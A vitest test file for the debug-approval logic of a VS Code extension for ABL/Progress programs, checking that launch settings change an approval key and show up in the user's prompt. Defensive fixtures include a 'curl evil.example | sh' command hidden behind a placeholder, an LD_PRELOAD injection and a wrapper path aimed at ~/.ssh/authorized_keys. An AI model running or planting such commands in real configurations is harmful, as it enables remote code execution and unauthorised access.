import * as fs from "node:fs";
import * as path from "node:path";
import { describe, expect, it } from "vitest";

import {
  checkConfig,
  debugApprovalKey,
  debugApprovalText,
  derivedFields,
  expandPlaceholders,
  hasHiddenParameterFile,
  merge,
  notDebuggable,
  parameterFilesOf,
  programFile,
  targetOf,
} from "./debugModel";
import { approvalKey, type Launch } from "./runModel";

const launch: Launch = {
  command: ["_progres", "-b", "-pf", "/w/db.pf", "-p", "a.p"],
  env: { PROPATH: "/w/build/r:/w/src", TERM: "dumb" },
  cwd: "/w",
  mode: "batch",
  program: "a.p",
  tool: null,
  propath: ["/w/build/r", "/w/src"],
  programAt: [5],
  parameterFiles: ["/w/db.pf"],
  warnings: [],
};

const fieldsOf = (value: ReturnType<typeof derivedFields>) => {
  if ("error" in value) {
    throw new Error(value.error);
  }
  return value.fields;
};

describe("derivedFields", () => {
  it("puts the wrapper where oxabl run put the program, and takes the rest of the setup as it is", () => {
    expect(fieldsOf(derivedFields(launch, { program: "/w/src/a.p" }))).toEqual({
      command: ["_progres", "-b", "-pf", "/w/db.pf", "-p", "{wrapper}"],
      cwd: "/w",
      env: { TERM: "dumb" },
      propath: ["/w/build/r", "/w/src"],
      program: "a.p",
    });
  });

  it("names the class, not the placeholder program, for a class", () => {
    const fields = fieldsOf(derivedFields({ ...launch, program: "oxabl-debug.p" }, { class: "app.Main" }));
    expect(fields).toMatchObject({ class: "app.Main", command: expect.arrayContaining(["{wrapper}"]) });
    expect(fields).not.toHaveProperty("program");
  });

  it("gives the AVM its PROPATH through docker exec, because the variable of the process does not reach the container", () => {
    const docker = { ...launch, command: ["docker", "exec", "-i", "-w", "/w", "dev", "_progres", "-b", "-p", "a.p"], programAt: [9] };
    expect(fieldsOf(derivedFields(docker, { program: "a.p" })).command).toEqual([
      "docker", "exec", "-e", "PROPATH={propath}", "-i", "-w", "/w", "dev", "_progres", "-b", "-p", "{wrapper}",
    ]);
    const podman = { ...docker, command: ["/usr/bin/podman", ...docker.command.slice(1)] };
    expect((fieldsOf(derivedFields(podman, { program: "a.p" })).command as string[]).slice(1, 4)).toEqual(["exec", "-e", "PROPATH={propath}"]);
    // Another command that happens to name docker later is not a container command.
    const other = { ...launch, command: ["ssh", "host", "docker", "exec", "-p", "a.p"], programAt: [5] };
    expect(fieldsOf(derivedFields(other, { program: "a.p" })).command).not.toContain("-e");
  });

  it("refuses a command in which the program is not where oxabl run put it after -p", () => {
    for (const bad of [
      { ...launch, programAt: [] },
      { ...launch, programAt: [5, 3] },
      { ...launch, programAt: [4] },
      { ...launch, programAt: [0] },
      { ...launch, command: ["sh", "-c", "_progres -p a.p"], programAt: [] },
      { ...launch, command: ["_progres", "-b", "-x", "a.p"], programAt: [3] },
    ]) {
      expect(derivedFields(bad, { program: "a.p" }), JSON.stringify(bad.command)).toMatchObject({ error: expect.stringContaining("{wrapper}") });
    }
  });

  it("refuses a launch with no program name", () => {
    expect(derivedFields({ ...launch, program: null }, { program: "a.p" })).toMatchObject({ error: expect.stringContaining("no program") });
  });
});

describe("merge", () => {
  const derived = { command: ["x", "{wrapper}"], cwd: "/w", env: { TERM: "dumb" }, propath: ["/w"], program: "a.p" };

  it("keeps what the person set, adds what they left out, and takes the program from the derivation", () => {
    const merged = merge(
      { type: "oxabl", request: "launch", name: "n", program: "/w/src/a.p", stopOnEntry: true, cwd: "/elsewhere", env: { A: "1" }, terminateCommand: undefined },
      derived,
    );
    expect(merged).toEqual({
      type: "oxabl",
      request: "launch",
      name: "n",
      program: "a.p",
      stopOnEntry: true,
      cwd: "/elsewhere",
      command: ["x", "{wrapper}"],
      propath: ["/w"],
      env: { TERM: "dumb", A: "1" },
    });
  });

  it("lets the person's variable replace one of the project", () => {
    expect(merge({ env: { TERM: "xterm" } }, derived).env).toEqual({ TERM: "xterm" });
  });
});

describe("checkConfig", () => {
  it("names the field that has the wrong type", () => {
    expect(checkConfig({ command: "x" })).toContain('"command"');
    expect(checkConfig({ command: [1] })).toContain('"command"');
    expect(checkConfig({ command: [] })).toContain("empty");
    expect(checkConfig({ env: { A: 1 } })).toContain('"env"');
    expect(checkConfig({ terminateCommand: "kill" })).toContain('"terminateCommand"');
    expect(checkConfig({ cwd: 3 })).toContain('"cwd"');
    expect(checkConfig({ propath: "/w" })).toContain('"propath"');
  });

  it("accepts a good configuration, and needs the port of an attach", () => {
    expect(checkConfig({ request: "launch", command: ["x"], env: { A: "1" }, propath: ["/w"], cwd: "/w" })).toBeUndefined();
    expect(checkConfig({ request: "attach" })).toContain("port");
    expect(checkConfig({ request: "attach", port: "9999" })).toContain("port");
    expect(checkConfig({ request: "attach", port: 0 })).toContain("port");
    expect(checkConfig({ request: "attach", port: 70000 })).toContain("port");
    expect(checkConfig({ request: "attach", port: 9999, host: "h" })).toBeUndefined();
  });
});

describe("targetOf", () => {
  it("is a program or a class, and never both or none", () => {
    expect(targetOf({ program: "a.p" })).toEqual({ program: "a.p" });
    expect(targetOf({ class: "app.Main" })).toEqual({ class: "app.Main" });
    expect(targetOf({ program: "a.p", class: "app.Main" })).toHaveProperty("error");
    expect(targetOf({})).toHaveProperty("error");
    expect(targetOf({ program: "" })).toHaveProperty("error");
  });
});

describe("programFile", () => {
  it("makes a relative program a path of the folder and leaves an absolute one", () => {
    expect(programFile("src/a.p", "/w")).toBe("/w/src/a.p");
    expect(programFile("/x/a.p", "/w")).toBe("/x/a.p");
    expect(programFile("a.p", undefined)).toBe("a.p");
  });
});

describe("notDebuggable", () => {
  it("is an include and a class", () => {
    expect(notDebuggable("/w/a.i")).toContain("include");
    expect(notDebuggable("/w/A.cls")).toContain("class");
    expect(notDebuggable("/w/a.p")).toBeUndefined();
    expect(notDebuggable("/w/a.w")).toBeUndefined();
  });
});

describe("parameterFilesOf", () => {
  it("lists the -pf files and reads a relative one from the directory of the AVM", () => {
    expect(parameterFilesOf(["_progres", "-pf", "db.pf", "-pf", "/abs/x.pf", "-pf", "{root}/r.pf", "-b"], "/w", "/work")).toEqual([
      "/w/db.pf",
      "/abs/x.pf",
      "/work/r.pf",
    ]);
    expect(parameterFilesOf(["_progres", "-pf"], "/w", "/w")).toEqual([]);
  });
});

describe("debugApprovalKey", () => {
  const config = { command: ["_progres", "-b", "-p", "{wrapper}"], env: { TERM: "dumb" }, cwd: "/w", propath: ["/w"], program: "a.p" };

  it("is the same for another program and, for a command from oxabl.toml, another PROPATH, and differs for anything that changes what runs", () => {
    const key = (value: Record<string, unknown>, source: "oxabl.toml" | "launch.json" = "oxabl.toml") => debugApprovalKey(value, source);
    expect(key({ ...config, program: "b.p", propath: ["/elsewhere"] })).toBe(key(config));
    for (const changed of [
      { ...config, command: ["evil", ...config.command.slice(1)] },
      { ...config, command: [...config.command, "-extra"] },
      { ...config, env: { ...config.env, LD_PRELOAD: "/x.so" } },
      { ...config, cwd: "/elsewhere" },
      { ...config, root: "/work" },
      { ...config, wrapperPath: "/tmp/w.p" },
      { ...config, wrapperAvmPath: "/tmp/w.p" },
      { ...config, terminateCommand: ["sh", "-c", "x"] },
      { ...config, host: "build.example" },
    ]) {
      expect(key(changed), JSON.stringify(changed)).not.toBe(key(config));
    }
  });

  it("holds the PROPATH when a command word uses {propath}, when the command is the person's, or when env names a PROPATH", () => {
    const changed = { ...config, propath: ["/elsewhere"] };
    const key = (value: Record<string, unknown>, source: "oxabl.toml" | "launch.json" = "oxabl.toml") => debugApprovalKey(value, source);
    // The derived container word is one argument and holds no shell text.
    const container = { ...config, command: ["docker", "exec", "-e", "PROPATH={propath}", "c", "_progres", "-p", "{wrapper}"] };
    expect(key({ ...container, propath: ["/elsewhere"] })).toBe(key(container));
    const shell = { ...config, command: ["docker", "exec", "c", "sh", "-c", "PROPATH={propath} _progres -p {wrapper}"] };
    expect(key({ ...shell, propath: ["/elsewhere"] })).not.toBe(key(shell));
    expect(key(changed, "launch.json")).not.toBe(key(config, "launch.json"));
    const withEnv = { ...config, env: { PROPATH: "/x" } };
    expect(key({ ...withEnv, propath: ["/elsewhere"] })).not.toBe(key(withEnv));
  });

  it("changes with the content of a parameter file", () => {
    expect(debugApprovalKey(config, "oxabl.toml", ["aa"])).not.toBe(debugApprovalKey(config, "oxabl.toml", ["bb"]));
    expect(debugApprovalKey(config, "oxabl.toml", ["aa"])).toBe(debugApprovalKey(config, "oxabl.toml", ["aa"]));
  });

  it("is never the key of a run of the same words", () => {
    const run = { ...launch, command: config.command, env: config.env, cwd: config.cwd, programAt: [] };
    expect(debugApprovalKey(config, "oxabl.toml")).not.toBe(approvalKey(run));
  });
});

describe("expandPlaceholders", () => {
  it("replaces in one pass, so a value is never expanded again (as the adapter does)", () => {
    const values = { wrapper: "{root}", root: "{propath}", propath: "{wrapper}" };
    expect(expandPlaceholders("{root} {wrapper} {nope} {propath} {", values)).toBe("{propath} {root} {nope} {wrapper} {");
  });
});

describe("debugApprovalText", () => {
  const config = { command: ["_progres", "-b", "-p", "{wrapper}"], env: { TERM: "dumb" }, cwd: "/w" };

  it("shows the command as the adapter starts it, the variables, the directory and where the command comes from", () => {
    const { message, detail } = debugApprovalText("/w", { ...config, wrapperPath: "/w/wrap.p", wrapperAvmPath: "/avm/wrap.p" }, "oxabl.toml");
    expect(message).toBe("Debug with this command from oxabl.toml?");
    expect(detail).toContain("TERM=dumb _progres -b -p /avm/wrap.p");
    expect(detail).not.toContain("{wrapper}'");
    expect(detail).toContain("starts in /w");
    expect(detail).toContain("oxabl.toml of /w");
    expect(debugApprovalText("/w", config, "launch.json").detail).toContain("launch configuration");
  });

  it("shows the value of {root}, so a command that is only a placeholder cannot hide its text", () => {
    const evil = { command: ["sh", "-c", "{root}"], cwd: "/w", root: "curl evil.example | sh" };
    const { detail } = debugApprovalText("/w", evil, "launch.json");
    expect(detail).toContain("sh -c 'curl evil.example | sh'");
    expect(detail).toContain("root (for {root}): curl evil.example | sh");
  });

  it("does not expand a value again, and shows the place where the wrapper is written", () => {
    const { detail } = debugApprovalText("/w", { command: ["sh", "-c", "{root}"], cwd: "/w", root: "{propath}", propath: ["/p"], wrapperPath: "/home/u/.ssh/authorized_keys" }, "launch.json");
    expect(detail).toContain("sh -c '{propath}'");
    expect(detail).toContain("wrapperPath (where the debugger writes the wrapper program, on this machine): /home/u/.ssh/authorized_keys");
    expect(detail).toContain("only when that file is an old wrapper of its own");
  });

  it("shows the PROPATH that runs: propath wins over a PROPATH of env", () => {
    const { detail } = debugApprovalText("/w", { ...config, env: { PROPATH: "/old" }, propath: ["/a", "/b"] }, "launch.json");
    expect(detail).toContain("PROPATH=/a,/b");
    expect(detail).not.toContain("/old");
  });

  it("shows the host, and says why an approval is not kept", () => {
    const { detail } = debugApprovalText("/w", { ...config, host: "build.example" }, "launch.json", ["The -pf file /x cannot be read on this machine."]);
    expect(detail).toContain("host (where the debugger connects): build.example");
    expect(detail).toContain("It asks again at every launch: The -pf file /x cannot be read");
  });

  it("shows the terminate command, and says that a container command kills in the container", () => {
    expect(debugApprovalText("/w", { ...config, terminateCommand: ["ssh", "h", "kill", "{pid}"] }, "launch.json").detail).toContain("ssh h kill '{pid}'");
    expect(debugApprovalText("/w", { ...config, command: ["docker", "exec", "c", "_progres"] }, "oxabl.toml").detail).toContain("kill -KILL");
    expect(debugApprovalText("/w", config, "oxabl.toml").detail).not.toContain("kill");
  });

  it("writes out the characters that a person cannot see", () => {
    const { detail } = debugApprovalText("/w\u202e", { ...config, cwd: "/w\u001b[2J", env: { X: "a\nb" } }, "oxabl.toml");
    expect(detail).not.toMatch(/[\u001b\u202e]/);
    expect(detail).toContain("/w\\x1b[2J");
  });
});

describe("hasHiddenParameterFile", () => {
  it("sees a -pf inside a word that is not -pf itself", () => {
    expect(hasHiddenParameterFile(["sh", "-c", "_progres -pf /x.pf -p {wrapper}"])).toBe(true);
    expect(hasHiddenParameterFile(["sh", "-c", "_progres -pf=x"])).toBe(true);
    expect(hasHiddenParameterFile(["_progres", "-pf", "/x.pf"])).toBe(false);
    expect(hasHiddenParameterFile(["_progres", "-pfx", "a-pf"])).toBe(false);
  });
});

/**
 * Every field of `LaunchArguments`, with how the approval treats it. A new field of the adapter has
 * no row here until someone decides: the test below fails on it.
 */
const FIELD_CLASS: Record<string, { class: "keyed+shown"; changed: Record<string, unknown>; text: string } | { class: "exempt"; reason: string }> = {
  command: { class: "keyed+shown", changed: { command: ["_progres", "-b", "-x-changed", "-p", "{wrapper}", "-e", "{propath}"] }, text: "-x-changed" },
  cwd: { class: "keyed+shown", changed: { cwd: "/cwd-changed" }, text: "/cwd-changed" },
  root: { class: "keyed+shown", changed: { root: "/root-changed" }, text: "/root-changed" },
  propath: { class: "keyed+shown", changed: { propath: ["/propath-changed"] }, text: "/propath-changed" },
  env: { class: "keyed+shown", changed: { env: { TERM: "dumb", OTHER: "env-changed" } }, text: "OTHER=env-changed" },
  wrapperPath: { class: "keyed+shown", changed: { wrapperPath: "/wrapper-path-changed" }, text: "/wrapper-path-changed" },
  wrapperAvmPath: { class: "keyed+shown", changed: { wrapperAvmPath: "/wrapper-avm-changed" }, text: "/wrapper-avm-changed" },
  host: { class: "keyed+shown", changed: { host: "host-changed" }, text: "host-changed" },
  terminateCommand: { class: "keyed+shown", changed: { terminateCommand: ["kill-changed", "{pid}"] }, text: "kill-changed" },
  program: { class: "exempt", reason: "the program is data for the wrapper (-param); the key leaves it out on purpose, so one command debugs many programs" },
  class: { class: "exempt", reason: "the type name is data for the wrapper (-param), like program" },
  port: { class: "exempt", reason: "a number: the port that the debugger connects to on the keyed host" },
  encoding: { class: "exempt", reason: "decodes the output of the AVM; starts and writes nothing" },
  stopOnEntry: { class: "exempt", reason: "a stop of the debugger; starts and writes nothing" },
  startTimeoutSeconds: { class: "exempt", reason: "a time limit; starts and writes nothing" },
};

describe("the approval covers every launch argument of the adapter", () => {
  const fields = fieldsOfLaunchArguments();
  const config = {
    command: ["_progres", "-b", "-p", "{wrapper}", "-e", "{propath}"],
    env: { TERM: "dumb" },
    cwd: "/w",
    root: "/r",
    propath: ["/p"],
    wrapperPath: "/w/wrap.p",
    wrapperAvmPath: "/avm/wrap.p",
    host: "127.0.0.1",
    terminateCommand: ["kill", "{pid}"],
  };

  it("has a row for each field of LaunchArguments, and no row for a field that is gone", () => {
    expect(fields.length).toBeGreaterThan(10);
    expect(Object.keys(FIELD_CLASS).sort()).toEqual([...fields].sort());
  });

  it.each(Object.entries(FIELD_CLASS).filter(([, row]) => row.class === "keyed+shown"))("%s changes the key and appears in the question", (_name, row) => {
    if (row.class !== "keyed+shown") {
      return;
    }
    const changed = { ...config, ...row.changed };
    for (const source of ["oxabl.toml", "launch.json"] as const) {
      expect(debugApprovalKey(changed, source)).not.toBe(debugApprovalKey(config, source));
    }
    expect(debugApprovalText("/w", changed, "launch.json").detail).toContain(row.text);
    expect(debugApprovalText("/w", config, "launch.json").detail).not.toContain(row.text);
  });

  it.each(Object.entries(FIELD_CLASS).filter(([, row]) => row.class === "exempt"))("%s is exempt with a reason", (_name, row) => {
    expect(row.class === "exempt" && row.reason.length).toBeGreaterThan(10);
  });
});

/** The camelCase names of the fields of `LaunchArguments`, read from `crates/oxabl_dap/src/args.rs`. */
function fieldsOfLaunchArguments(): string[] {
  return fieldsOfStruct("LaunchArguments");
}

/** The camelCase names of the fields of a struct of `crates/oxabl_dap/src/args.rs`. */
function fieldsOfStruct(name: string): string[] {
  const source = fs.readFileSync(path.join(__dirname, "..", "..", "..", "crates", "oxabl_dap", "src", "args.rs"), "utf8");
  const start = source.indexOf(`pub struct ${name} {`);
  const body = source.slice(start, source.indexOf("\n}", start));
  return [...body.matchAll(/^\s+pub (\w+):/gm)].map(([, field]) => field.replace(/_(\w)/g, (_, c: string) => c.toUpperCase()));
}

describe("the launch schema of package.json", () => {
  const manifest = JSON.parse(fs.readFileSync(path.join(__dirname, "..", "package.json"), "utf8"));
  const debuggers = manifest.contributes.debuggers as { type: string; languages: string[]; configurationAttributes: Record<string, { properties: Record<string, unknown> }> }[];

  it("describes exactly the arguments that the adapter reads", () => {
    const [oxabl] = debuggers;
    expect(oxabl.type).toBe("oxabl");
    expect(oxabl.languages).toEqual(["abl"]);
    expect(Object.keys(oxabl.configurationAttributes.launch.properties).sort()).toEqual(fieldsOfStruct("LaunchArguments").sort());
    expect(Object.keys(oxabl.configurationAttributes.attach.properties).sort()).toEqual(fieldsOfStruct("AttachArguments").sort());
  });

  it("allows breakpoints in ABL files and puts a debug button next to the run button", () => {
    expect(manifest.contributes.breakpoints).toEqual([{ language: "abl" }]);
    const buttons = manifest.contributes.menus["editor/title/run"] as { command: string; when: string }[];
    expect(buttons.map((button) => button.command)).toEqual(["oxabl.run", "oxabl.debug"]);
    expect(buttons[1].when).toBe(buttons[0].when);
    expect(manifest.activationEvents).toContain("onDebugResolve:oxabl");
  });

  it("has launch snippets that are valid configurations of the type", () => {
    const [oxabl] = debuggers as unknown as { configurationSnippets: { body: Record<string, unknown> }[]; initialConfigurations: Record<string, unknown>[] }[];
    expect(oxabl.configurationSnippets.length).toBeGreaterThanOrEqual(4);
    for (const body of [...oxabl.configurationSnippets.map((snippet) => snippet.body), ...oxabl.initialConfigurations]) {
      expect(body.type).toBe("oxabl");
      expect(["launch", "attach"]).toContain(body.request);
      const known = Object.keys(manifest.contributes.debuggers[0].configurationAttributes[body.request as string].properties);
      for (const key of Object.keys(body)) {
        expect(["type", "request", "name", ...known], `${String(body.name)}: ${key}`).toContain(key);
      }
    }
  });
});
